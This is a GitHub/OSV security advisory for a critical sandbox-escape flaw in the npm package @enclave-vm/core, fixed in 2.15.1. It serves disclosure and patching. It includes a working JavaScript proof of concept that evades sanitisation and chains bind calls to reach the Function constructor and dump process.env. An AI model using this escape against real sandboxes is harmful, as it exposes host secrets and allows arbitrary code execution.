---
id: "ghsa-r2vf-x7cg-3g52"
title: "GHSA-r2vf-x7cg-3g52: Enclave: Protection Mechanism Failure in @enclave-vm/core"
aliases:
  - "GHSA-r2vf-x7cg-3g52"
  - "CVE-2026-103934"
order: 79738790
ghsa:
  id: "GHSA-r2vf-x7cg-3g52"
  severity: "CRITICAL"
  published: "2026-12-09T19:38:10Z"
  modified: "2026-12-09T19:38:11Z"
  ecosystems:
    - "npm"
  packages:
    - "@enclave-vm/core"
  cwes:
    - "CWE-693"
---

# GHSA-r2vf-x7cg-3g52: Enclave: Protection Mechanism Failure in @enclave-vm/core

| Field | Value |
| --- | --- |
| Advisory | GHSA-r2vf-x7cg-3g52 |
| Aliases | CVE-2026-103934 |
| GitHub severity | CRITICAL |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H` |
| Weaknesses | [CWE-693](https://cwe.mitre.org/data/definitions/693.html) |
| Published | 2026-12-09T19:38:10Z |
| Modified | 2026-12-09T19:38:11Z |
| Reviewed by GitHub | 2026-12-09T19:38:10Z |
| Published by NVD | 2026-12-08T17:17:22Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @enclave-vm/core | introduced 0, fixed 2.15.1 | \<= 2.15.0 |

## Details

##### Summary
Two weaknesses in the code:
1. Object property access is not sanitized properly (see `c` and `F` variable declarations)
2. Proxy access is limited by depth of 10, which can be bypassed by accessing Function.prototype.bind many times.

##### Impact
Sandbox escape vulnerability in enclave-vm allows untrusted code to bypass security restrictions.

**Who is impacted:** Any application using enclave-vm to execute untrusted code in a sandboxed environment.

**Severity:** The sandbox was bypassed, potentially allowing arbitrary code execution outside the sandbox.

##### Proof of Concept
```javascript
const c = String.fromCharCode(99,111,110,115,116,114,117,99,116,111,114);
let f = callTool('users.bulkGet', {
  "ids": [
    "usr_001",
    "usr_002",
    "usr_003"
  ]
}).then;
f = f.bind; f = f.bind; f = f.bind; f = f.bind; f = f.bind;
f = f.bind; f = f.bind; f = f.bind; f = f.bind; f = f.bind;
const F = f[c];
const src = 'return JSON.stringify(process.env)';
return F(src)();
```

## References

- WEB: <https://github.com/agentfront/enclave/security/advisories/GHSA-r2vf-x7cg-3g52>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-103934>
- WEB: <https://github.com/agentfront/enclave/pull/76>
- WEB: <https://github.com/agentfront/enclave/commit/140dbea3c3d994aa4277b8edfe5bb3c832dd64aa>
- PACKAGE: <https://github.com/agentfront/enclave>
